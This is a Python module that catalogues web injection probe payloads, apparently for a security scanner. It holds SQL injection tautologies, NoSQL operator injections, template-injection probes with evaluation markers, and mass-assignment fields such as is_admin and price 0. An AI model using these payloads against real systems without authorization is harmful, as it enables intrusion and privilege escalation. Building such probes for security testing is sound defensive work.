"""Curated injection probe payloads with detection metadata.

Payloads are data, not random strings: every entry declares the attack family,
the syntactic shape that triggers it, and (for template injection) a marker the
server only emits when the expression is actually evaluated.
"""

from __future__ import annotations

from dataclasses import dataclass
from typing import Any


@dataclass(frozen=True)
class Payload:
    label: str
    value: Any
    family: str
    kind: str
    marker: str | None = None
    description: str = ""

    def to_dict(self) -> dict[str, Any]:
        return {
            "label": self.label,
            "value": self.value,
            "family": self.family,
            "kind": self.kind,
            "marker": self.marker,
        }


SQLI_PAYLOADS: tuple[Payload, ...] = (
    Payload("quote", "'", "sqli", "error", description="Unbalanced quote to trigger a parse error."),
    Payload("tautology-classic", "' OR '1'='1", "sqli", "tautology"),
    Payload("tautology-numeric", "1' OR '1'='1' --", "sqli", "tautology"),
    Payload("tautology-like", "%' OR '1'='1' --", "sqli", "tautology"),
    Payload("union-select", "' UNION SELECT 1 --", "sqli", "union"),
    Payload("double-quote-tautology", '" OR ""="', "sqli", "tautology"),
    Payload("comment-truncation", "admin'--", "sqli", "error"),
    Payload("boolean-false", "' AND '1'='2", "sqli", "probe"),
)

NOSQLI_PAYLOADS: tuple[Payload, ...] = (
    Payload("ne-null", {"$ne": None}, "nosqli", "operator"),
    Payload("gt-empty", {"$gt": ""}, "nosqli", "operator"),
    Payload("regex-all", {"$regex": ".*"}, "nosqli", "operator"),
    Payload("where-true", {"$where": "1 == 1"}, "nosqli", "operator"),
    Payload("in-admin", {"$in": ["admin", "root"]}, "nosqli", "operator"),
)

SSTI_PAYLOADS: tuple[Payload, ...] = (
    Payload("jinja-multiply", "{{7*7}}", "ssti", "template", marker="49"),
    Payload("jinja-string-multiply", "{{7*'7'}}", "ssti", "template", marker="7777777"),
    Payload("erb-expression", "<%= 7*7 %>", "ssti", "template", marker="49"),
    Payload("jsp-el", "${7*7}", "ssti", "template", marker="49"),
    Payload("ruby-interpolation", "#{7*7}", "ssti", "template", marker="49"),
)

PAYLOAD_FAMILIES: dict[str, tuple[Payload, ...]] = {
    "sqli": SQLI_PAYLOADS,
    "nosqli": NOSQLI_PAYLOADS,
    "ssti": SSTI_PAYLOADS,
}

EXTRA_FIELDS: tuple[tuple[str, Any], ...] = (
    ("is_admin", True),
    ("role", "admin"),
    ("owner", "attacker"),
    ("balance", 1000000),
    ("tenant_id", "attacker"),
    ("price", 0),
)

INT32_MIN = -(2**31)
INT32_MAX = 2**31 - 1
INT64_MIN = -(2**63)
INT64_MAX = 2**63 - 1
